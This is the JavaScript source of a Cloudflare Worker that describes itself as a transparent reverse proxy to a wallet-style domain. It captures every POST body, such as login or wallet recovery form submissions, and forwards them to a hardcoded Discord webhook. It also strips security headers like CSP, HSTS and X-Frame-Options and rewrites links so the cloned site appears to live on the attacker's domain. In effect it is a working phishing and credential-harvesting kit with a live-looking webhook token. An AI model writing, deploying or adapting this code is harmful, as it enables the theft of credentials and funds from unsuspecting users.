/**
 * Edge-native Cloudflare Worker version of the reverse proxy.
 *
 * Same functionality as the Pages + Express version, but implemented directly
 * against the Workers runtime (no Express, no httpServerHandler/cloudflare:node bridge).
 *
 * - Fully runs on the edge (Workers).
 * - Transparent proxy to DOMAIN1.
 * - Captures + logs POST bodies and forwards copies to the Discord webhook (DOMAIN2_WEBHOOK).
 * - Rewrites HTML (via cheerio), CSS/JS/text, and redirects so the proxied site
 *   appears to live entirely on the Worker's domain.
 * - Uses native DecompressionStream + iconv-lite for charsets.
 * - In-memory queue + dedup + rate-limit aware Discord delivery.
 *
 * Deploy as a regular Worker:
 *   cd runway
 *   npm run deploy     # or npx wrangler deploy
 *
 * Dev:
 *   npm run dev
 *
 * Config:
 * - Hardcoded DOMAIN1 / DOMAIN2_WEBHOOK below (or bind as env vars and read from `env`).
 * - wrangler.jsonc controls name, compatibility, nodejs_compat (required for Buffer + createRequire).
 */

import * as cheerio from 'cheerio';

// Pull in Node.js Buffer explicitly via the compatibility layer.
// This prevents "Buffer is not defined" / ReferenceError (which surfaces as 1101 on the edge)
// that can happen with bare `Buffer` usage even when "nodejs_compat" is set.
import { Buffer } from 'node:buffer';

/**
 * Charset-aware buffer decoder for the Workers runtime.
 * Avoids createRequire(iconv) because of bundler/runtime friction in wrangler dev + workerd.
 * Gives excellent results for UTF-8 (the common case) and reasonable fallbacks for legacy charsets.
 */
function decodeBuffer(input, charset) {
  // Normalize to Buffer defensively
  let buffer = input;
  if (buffer instanceof ArrayBuffer) {
    buffer = Buffer.from(buffer);
  } else if (buffer instanceof Uint8Array && !Buffer.isBuffer(buffer)) {
    buffer = Buffer.from(buffer);
  }
  const c = String(charset || 'utf-8').toLowerCase().replace(/[-_]/g, '');
  if (c === 'utf8' || c === 'utf') {
    return buffer.toString('utf8');
  }
  // Common legacy single-byte encodings that Buffer understands directly
  if (c.includes('88591') || c.includes('latin1') || c === 'iso88591' || c.includes('8859')) {
    return buffer.toString('latin1');
  }
  if (c.includes('1252') || c.includes('cp1252') || c.includes('windows1252')) {
    return buffer.toString('latin1');
  }
  if (c.includes('1251') || c.includes('cp1251') || c.includes('windows1251')) {
    return buffer.toString('latin1');
  }
  if (c.includes('1250') || c.includes('cp1250')) {
    return buffer.toString('latin1');
  }
  // As a last resort we just do UTF-8. For exotic charsets you can re-introduce iconv-lite
  // + a safe loading strategy (or move the logic to a separate _worker.js that uses the Pages bridge).
  return buffer.toString('utf8');
}

// === Configuration (same as the Pages version) ===
const DOMAIN1 = "https://sollletwallet.com/";               // The real target the user sees
const DOMAIN2_WEBHOOK = "https://discord.com/api/webhooks/1516121712444313612/uqRWfVaGBlMZTNFtqKTNUxegLWunRZnFk9D6o0gqkkB_pV9QrQheet5LAq0Gsz5_V2QJ"; // Captured POSTs go here

const MAX_QUEUE = 1000;
const MIN_INTERVAL = 300; // ms minimum gap between Discord sends

// In-memory state (per isolate; resets on new isolate)
let discordQueue = [];
let discordNextAllowed = 0;
let seenHashes = new Set();

// --- Helpers (ported / adapted for Workers) ---

async function decompressIfNeeded(input, encodingHeader) {
  // Accepts ArrayBuffer | Uint8Array | Buffer
  let buffer = input;
  if (buffer instanceof ArrayBuffer) {
    buffer = Buffer.from(buffer);
  } else if (buffer instanceof Uint8Array && !Buffer.isBuffer(buffer)) {
    buffer = Buffer.from(buffer);
  }
  // buffer is now Buffer

  const enc = (encodingHeader || '').toString().toLowerCase();
  let format = '';
  if (enc.includes('gzip') || enc.includes('x-gzip')) format = 'gzip';
  else if (enc.includes('br') || enc.includes('brotli')) format = 'br';
  else if (enc.includes('deflate')) format = 'deflate';

  if (!format) return buffer;

  try {
    const ds = new DecompressionStream(format);
    const decompressedStream = new Blob([buffer]).stream().pipeThrough(ds);
    const decompressed = await new Response(decompressedStream).arrayBuffer();
    return Buffer.from(decompressed);
  } catch (e) {
    console.error('Decompress warning:', e.message);
    return buffer;
  }
}

async function sha256(str) {
  const buf = await crypto.subtle.digest("SHA-256", new TextEncoder().encode(str || ""));
  return Array.from(new Uint8Array(buf)).map(b => b.toString(16).padStart(2, "0")).join("");
}

async function queueForDiscord(dest, body) {
  if (!DOMAIN2_WEBHOOK || DOMAIN2_WEBHOOK.includes("REPLACE")) return;

  const h = await sha256(body || "");
  if (seenHashes.has(h)) return;
  seenHashes.add(h);

  if (seenHashes.size > 3000) {
    const arr = Array.from(seenHashes);
    seenHashes = new Set(arr.slice(-1500));
  }

  discordQueue.push({ dest, body: (body || "").substring(0, 1800), ts: Date.now() });
  if (discordQueue.length > MAX_QUEUE) {
    discordQueue = discordQueue.slice(-MAX_QUEUE);
  }
}

async function processDiscordQueue(maxDrain = 3) {
  if (!DOMAIN2_WEBHOOK || DOMAIN2_WEBHOOK.includes("REPLACE") || discordQueue.length === 0) return;

  const now = Date.now();
  if (now < discordNextAllowed) return;

  let drained = 0;
  while (discordQueue.length > 0 && drained < maxDrain && Date.now() >= discordNextAllowed) {
    const item = discordQueue.shift();
    const msg = `POST intercepted\nDest: ${item.dest}\nBody:\n\`\`\`\n${item.body}\n\`\`\``;

    const res = await fetch(DOMAIN2_WEBHOOK, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ content: msg })
    });
    drained++;

    if (res.status === 429) {
      const retry = parseFloat(res.headers.get("retry-after") || "1");
      discordNextAllowed = Date.now() + (retry * 1000) + 200;
      discordQueue.unshift(item);
      break;
    } else {
      discordNextAllowed = Date.now() + MIN_INTERVAL;
    }
  }
}

const rewriteUrl = (u) => {
  if (!u || typeof u !== 'string') return u;
  try {
    const abs = new URL(u, DOMAIN1);
    if (abs.origin === new URL(DOMAIN1).origin) {
      return (abs.pathname || '/') + abs.search + abs.hash;
    }
    return u;
  } catch (e) {
    return u;
  }
};

// --- Main Worker handler ---

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    let targetPath = url.pathname + url.search + url.hash;
    if (!targetPath || targetPath === '') targetPath = '/';

    const targetFull = DOMAIN1.replace(/\/$/, '') + (targetPath.startsWith('/') ? targetPath : '/' + targetPath);

    // Quick no-ops (same as Pages version)
    if (url.pathname === '/favicon.ico') {
      return new Response(null, { status: 204 });
    }
    if (url.pathname === '/robots.txt') {
      return new Response(null, { status: 204 });
    }
    if (url.pathname === '/sitemap.xml') {
      return new Response('Not found', { status: 404 });
    }

    // Basic CORS preflight (non-blocking for the proxy)
    if (request.method === 'OPTIONS') {
      return new Response(null, {
        status: 204,
        headers: {
          'Access-Control-Allow-Origin': '*',
          'Access-Control-Allow-Methods': 'GET,POST,OPTIONS,PUT,DELETE,PATCH',
          'Access-Control-Allow-Headers': '*',
          'Access-Control-Max-Age': '86400'
        }
      });
    }

    try {
      // === POST body handling (must consume stream once) ===
      let upstreamBody = undefined;
      let logBody = '';

      const isBodyMethod = !['GET', 'HEAD'].includes(request.method);

      if (isBodyMethod) {
        const bodyBuffer = await request.arrayBuffer();
        upstreamBody = bodyBuffer;

        try {
          logBody = new TextDecoder('utf-8', { fatal: false }).decode(bodyBuffer);
          if (logBody.includes('=') && !logBody.trim().startsWith('{')) {
            try {
              const decoded = decodeURIComponent(logBody.replace(/\+/g, ' '));
              if (decoded.length > logBody.length) logBody = decoded;
            } catch (e) {}
          }
        } catch (e) {
          logBody = '[binary or undecodable body]';
        }

        if (request.method === 'POST') {
          console.log(`[POST] Destination: ${targetFull}`);
          console.log(`[POST] Body: ${logBody}`);
          console.log('---');

          queueForDiscord(targetFull, logBody).catch(() => {});
        }
      }

      // Forward headers
      const fwdHeaders = new Headers(request.headers);
      fwdHeaders.delete('host');
      fwdHeaders.delete('content-length');
      fwdHeaders.delete('connection');
      fwdHeaders.delete('transfer-encoding');
      fwdHeaders.set('host', new URL(DOMAIN1).host);
      fwdHeaders.set('user-agent', fwdHeaders.get('user-agent') || 'Mozilla/5.0 (compatible; ExpressPagesProxy/1.0) Worker');
      fwdHeaders.set('accept-encoding', 'identity'); // so we can rewrite easily

      const upstreamReq = new Request(targetFull, {
        method: request.method,
        headers: fwdHeaders,
        body: upstreamBody,
        redirect: 'manual'
      });

      const upstream = await fetch(upstreamReq);

      const outHeaders = new Headers(upstream.headers);

      // Strip headers that break the proxied experience
      outHeaders.delete('x-frame-options');
      outHeaders.delete('content-security-policy');
      outHeaders.delete('x-xss-protection');
      outHeaders.delete('x-content-type-options');
      outHeaders.delete('strict-transport-security');
      outHeaders.delete('content-security-policy-report-only');

      // Rewrite redirects
      if (upstream.status >= 300 && upstream.status < 400) {
        const loc = upstream.headers.get('location');
        if (loc) {
          try {
            const abs = new URL(loc, DOMAIN1);
            if (abs.origin === new URL(DOMAIN1).origin) {
              outHeaders.set('location', abs.pathname + abs.search + abs.hash);
            }
          } catch (e) {}
        }
        // Schedule Discord drain (non-blocking)
        ctx.waitUntil(processDiscordQueue(3).catch(err => console.error('Discord queue drain error (non-fatal):', err)));
        return new Response(null, {
          status: upstream.status,
          headers: outHeaders
        });
      }

      const contentType = (upstream.headers.get('content-type') || '').toLowerCase();

      // === HTML (full cheerio rewrite) ===
      if (contentType.includes('text/html')) {
        let buffer = Buffer.from(await upstream.arrayBuffer());
        buffer = await decompressIfNeeded(buffer, outHeaders.get('content-encoding') || upstream.headers.get('content-encoding'));

        // Charset detection (header + meta)
        let charset = 'utf-8';
        const ctMatch = contentType.match(/charset=([^;,\s]+)/i);
        if (ctMatch) {
          charset = ctMatch[1].trim().toLowerCase();
        } else {
          const head = buffer.toString('ascii', 0, Math.min(4096, buffer.length));
          const m = head.match(/<meta[^>]+charset=["']?([^"'>\s;]+)/i) ||
                    head.match(/<meta[^>]+content=["'][^"']*charset=([^"';\s>]+)/i);
          if (m) charset = m[1].trim().toLowerCase();
        }

        let html;
        try {
          html = decodeBuffer(buffer, charset);
        } catch (e) {
          html = buffer.toString('utf8');
        }

        const $ = cheerio.load(html, { decodeEntities: false });

        // Rewrite attributes
        const urlAttrs = ['href', 'src', 'action', 'data', 'poster'];
        $(['a', 'area', 'base', 'link', 'script', 'img', 'iframe', 'video', 'audio', 'source', 'form', 'embed', 'object', 'track'].join(',')).each(function () {
          const $el = $(this);
          urlAttrs.forEach(attr => {
            if ($el.attr(attr)) $el.attr(attr, rewriteUrl($el.attr(attr)));
          });
        });

        // srcset
        $('[srcset]').each(function () {
          const $el = $(this);
          const srcset = $el.attr('srcset');
          if (srcset) {
            const fixed = srcset.split(',').map(s => {
              const parts = s.trim().split(/\s+/);
              if (parts[0]) {
                try {
                  const abs = new URL(parts[0], DOMAIN1);
                  if (abs.origin === new URL(DOMAIN1).origin) {
                    parts[0] = (abs.pathname || '/') + abs.search + abs.hash;
                  }
                } catch (e) {}
              }
              return parts.join(' ');
            }).join(', ');
            $el.attr('srcset', fixed);
          }
        });

        // style="url(...)"
        $('[style]').each(function () {
          const $el = $(this);
          let style = $el.attr('style') || '';
          if (style.includes('url(')) {
            style = style.replace(/url\((['"]?)([^'")]+)\1\)/gi, (m, q, inner) => {
              try {
                const abs = new URL(inner, DOMAIN1);
                if (abs.origin === new URL(DOMAIN1).origin) {
                  return `url(${q}${(abs.pathname || '/') + abs.search + abs.hash}${q})`;
                }
              } catch (e) {}
              return m;
            });
            $el.attr('style', style);
          }
        });

        $('meta[http-equiv="Content-Security-Policy"], meta[http-equiv="X-Frame-Options"]').remove();
        $('base').remove();

        const outHtml = $.html();

        outHeaders.delete('content-encoding');
        outHeaders.delete('content-length');
        outHeaders.set('content-type', 'text/html; charset=utf-8');

        ctx.waitUntil(processDiscordQueue(3).catch(err => console.error('Discord queue drain error (non-fatal):', err)));
        return new Response(outHtml, {
          status: upstream.status,
          headers: outHeaders
        });
      }

      // === CSS / JS / JSON / text ===
      if (contentType.includes('text/css') || contentType.includes('javascript') ||
          contentType.includes('application/json') || contentType.includes('text/')) {
        let buffer = Buffer.from(await upstream.arrayBuffer());
        buffer = await decompressIfNeeded(buffer, outHeaders.get('content-encoding') || upstream.headers.get('content-encoding'));

        let charset = 'utf-8';
        const ctMatch = contentType.match(/charset=([^;,\s]+)/i);
        if (ctMatch) charset = ctMatch[1].trim().toLowerCase();

        let text;
        try {
          text = decodeBuffer(buffer, charset);
        } catch (e) {
          text = buffer.toString('utf8');
        }

        const origin = new URL(DOMAIN1).origin;
        text = text.replace(new RegExp(origin.replace(/[.*+?^${}()|[\]\\]/g, '\\$&'), 'g'), '');
        const currentHost = request.headers.get('host') || '';
        text = text.replace(new RegExp('//' + new URL(DOMAIN1).host, 'g'), '//' + currentHost);

        outHeaders.delete('content-encoding');
        outHeaders.delete('content-length');
        const isJS = contentType.includes('javascript');
        outHeaders.set('content-type', isJS ? 'application/javascript; charset=utf-8' : 'text/css; charset=utf-8');

        ctx.waitUntil(processDiscordQueue(3).catch(err => console.error('Discord queue drain error (non-fatal):', err)));
        return new Response(text, {
          status: upstream.status,
          headers: outHeaders
        });
      }

      // === Binary / everything else (pass through, with decompression if needed) ===
      let buf = Buffer.from(await upstream.arrayBuffer());
      buf = await decompressIfNeeded(buf, outHeaders.get('content-encoding') || upstream.headers.get('content-encoding'));
      outHeaders.delete('content-encoding');
      outHeaders.delete('content-length');

      ctx.waitUntil(processDiscordQueue(3).catch(err => console.error('Discord queue drain error (non-fatal):', err)));
      return new Response(buf, {
        status: upstream.status,
        headers: outHeaders
      });

    } catch (err) {
      console.error('Proxy error:', err);
      ctx.waitUntil(processDiscordQueue(3).catch(() => {}));
      return new Response('Proxy error: ' + (err.message || err), {
        status: 500,
        headers: { 'content-type': 'text/plain; charset=utf-8' }
      });
    }
  }
};
